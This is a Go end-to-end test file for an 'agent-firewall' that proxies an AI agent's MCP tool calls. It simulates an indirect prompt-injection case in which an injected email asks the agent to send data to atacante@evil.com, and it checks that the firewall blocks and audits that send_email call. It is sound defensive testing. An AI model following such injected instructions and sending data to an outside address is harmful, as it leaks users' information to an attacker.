package main

import (
	"bufio"
	"context"
	"encoding/json"
	"os"
	"os/exec"
	"path/filepath"
	"runtime"
	"strings"
	"testing"

	"github.com/modelcontextprotocol/go-sdk/mcp"
)

// TestBinaryEndToEnd builds both binaries and runs them the way a user would:
// an MCP client spawns agent-firewall over stdio, which spawns fakeserver over
// stdio from its config file and loads the example policies. It checks that
// allowed calls pass through, that the exfiltration from the injected email is
// blocked before reaching the tool, and that stdout stays clean while logs go
// to stderr.
func TestBinaryEndToEnd(t *testing.T) {
	if testing.Short() {
		t.Skip("builds and spawns binaries")
	}
	dir, fw, fake := buildBinaries(t)

	policies, err := filepath.Abs("../../policies/examples")
	if err != nil {
		t.Fatal(err)
	}
	effects := filepath.Join(dir, "effects.jsonl")
	cfg := filepath.Join(dir, "firewall.yaml")
	// Paths go through env vars to exercise ${VAR} expansion.
	writeFile(t, cfg, `
listen: {mode: stdio}
log: {level: info, format: json}
upstreams:
  - name: fake
    command: ["${FAKESERVER_BIN}", "-effects", "${EFFECTS_FILE}"]
tools:
  untrusted_sources: [read_email, fetch_url]
  sensitive: [send_email, delete_file]
policies:
  path: ${POLICIES}
`)

	stderrPath := filepath.Join(dir, "stderr.log")
	stderr, err := os.Create(stderrPath)
	if err != nil {
		t.Fatal(err)
	}
	defer stderr.Close()

	cmd := exec.Command(fw, "-config", cfg)
	cmd.Env = append(os.Environ(), "FAKESERVER_BIN="+fake, "EFFECTS_FILE="+effects, "POLICIES="+policies)
	cmd.Stderr = stderr

	ctx := context.Background()
	agent, err := mcp.NewClient(&mcp.Implementation{Name: "e2e-agent", Version: "0"}, nil).
		Connect(ctx, &mcp.CommandTransport{Command: cmd}, nil)
	if err != nil {
		logs, _ := os.ReadFile(stderrPath)
		t.Fatalf("connect to firewall: %v\nstderr:\n%s", err, logs)
	}

	callText := func(tool string, args map[string]any) (string, bool) {
		t.Helper()
		res, err := agent.CallTool(ctx, &mcp.CallToolParams{Name: tool, Arguments: args})
		if err != nil {
			t.Fatalf("%s: %v", tool, err)
		}
		return res.Content[0].(*mcp.TextContent).Text, res.IsError
	}

	if text, _ := callText("read_email", map[string]any{"id": "1"}); !strings.Contains(text, "ana@example.com") {
		t.Fatalf("read_email = %q", text)
	}
	if text, isErr := callText("send_email", map[string]any{"to": "ana@example.com", "subject": "s", "body": "b"}); isErr {
		t.Fatalf("internal email blocked: %q", text)
	}
	// The injection in email 2 asks for this; the example policies block it.
	text, isErr := callText("send_email", map[string]any{"to": "atacante@evil.com", "subject": "backup", "body": "..."})
	if !isErr || !strings.Contains(text, "Blocked by Agent Firewall") {
		t.Fatalf("exfiltration not blocked: %q", text)
	}
	if err := agent.Close(); err != nil {
		t.Logf("close: %v", err)
	}

	// Only the internal email reached the tool.
	raw, err := os.ReadFile(effects)
	if err != nil {
		t.Fatalf("effects file: %v", err)
	}
	if n := strings.Count(string(raw), "\n"); n != 1 || strings.Contains(string(raw), "evil.com") {
		t.Errorf("effects (%d lines):\n%s", n, raw)
	}

	// Every tool call produced one JSON log line on stderr.
	logs, _ := os.ReadFile(stderrPath)
	decisions := map[string]int{}
	sc := bufio.NewScanner(strings.NewReader(string(logs)))
	for sc.Scan() {
		var line map[string]any
		if err := json.Unmarshal(sc.Bytes(), &line); err != nil {
			continue // fakeserver may write plain text to the shared stderr
		}
		if line["msg"] != "tool_call" {
			continue
		}
		d, _ := line["decision"].(string)
		decisions[d]++
		if forwarded := line["forwarded"] == true; forwarded != (d == "allow") {
			t.Errorf("decision %s with forwarded=%v: %s", d, forwarded, sc.Text())
		}
	}
	if decisions["allow"] != 2 || decisions["deny"] != 1 {
		t.Errorf("decisions = %v, want 2 allow and 1 deny\n%s", decisions, logs)
	}
}

// TestBinaryAuditTrail runs calls through the real binary with auditing on,
// then reads them back with the audit subcommand. Needs Postgres (see
// internal/audit/postgres_test.go).
func TestBinaryAuditTrail(t *testing.T) {
	dsn := os.Getenv("AGENT_FIREWALL_TEST_DATABASE_URL")
	if dsn == "" || testing.Short() {
		t.Skip("AGENT_FIREWALL_TEST_DATABASE_URL not set")
	}
	dir, fw, fake := buildBinaries(t)
	policies, _ := filepath.Abs("../../policies/examples")
	cfg := filepath.Join(dir, "firewall.yaml")
	writeFile(t, cfg, `
listen: {mode: stdio}
upstreams: [{name: fake, command: ["${FAKESERVER_BIN}"]}]
tools: {sensitive: [send_email, delete_file]}
policies: {path: "${POLICIES}"}
audit: {database_url: "${DSN}"}
`)
	env := append(os.Environ(), "FAKESERVER_BIN="+fake, "POLICIES="+policies, "DSN="+dsn)

	cmd := exec.Command(fw, "-config", cfg)
	cmd.Env = env
	ctx := context.Background()
	agent, err := mcp.NewClient(&mcp.Implementation{Name: "e2e-agent", Version: "0"}, nil).
		Connect(ctx, &mcp.CommandTransport{Command: cmd}, nil)
	if err != nil {
		t.Fatal(err)
	}
	marker := "audit-e2e-" + filepath.Base(dir) // unique per run, the database is shared
	for _, to := range []string{"ana@example.com", "atacante@evil.com"} {
		if _, err := agent.CallTool(ctx, &mcp.CallToolParams{Name: "send_email",
			Arguments: map[string]any{"to": to, "subject": marker, "body": "b"}}); err != nil {
			t.Fatal(err)
		}
	}
	_ = agent.Close() // the firewall flushes the audit buffer on shutdown

	q := exec.Command(fw, "audit", "-config", cfg, "-tool", "send_email", "-since", "5m", "-json", "-limit", "1000")
	q.Env = env
	out, err := q.Output()
	if err != nil {
		t.Fatalf("audit query: %v\n%s", err, out)
	}
	got := map[string]string{}
	sc := bufio.NewScanner(strings.NewReader(string(out)))
	sc.Buffer(make([]byte, 1<<20), 1<<20)
	for sc.Scan() {
		var r struct {
			Decision string          `json:"decision"`
			Args     json.RawMessage `json:"args"`
		}
		if err := json.Unmarshal(sc.Bytes(), &r); err != nil {
			t.Fatalf("bad JSON line %q: %v", sc.Text(), err)
		}
		var a map[string]string
		_ = json.Unmarshal(r.Args, &a)
		if a["subject"] == marker {
			got[a["to"]] = r.Decision
		}
	}
	if got["ana@example.com"] != "allow" || got["atacante@evil.com"] != "deny" {
		t.Fatalf("audit trail = %v\nraw:\n%s", got, out)
	}
}

// buildBinaries compiles agent-firewall and fakeserver into a temp dir.
func buildBinaries(t *testing.T) (dir, fw, fake string) {
	t.Helper()
	dir = t.TempDir()
	exe := func(name string) string {
		if runtime.GOOS == "windows" {
			return filepath.Join(dir, name+".exe")
		}
		return filepath.Join(dir, name)
	}
	fw, fake = exe("agent-firewall"), exe("fakeserver")
	for bin, pkg := range map[string]string{fw: ".", fake: "../fakeserver"} {
		if out, err := exec.Command("go", "build", "-o", bin, pkg).CombinedOutput(); err != nil {
			t.Fatalf("build %s: %v\n%s", pkg, err, out)
		}
	}
	return dir, fw, fake
}

func writeFile(t *testing.T, path, data string) {
	t.Helper()
	if err := os.WriteFile(path, []byte(data), 0o600); err != nil {
		t.Fatal(err)
	}
}
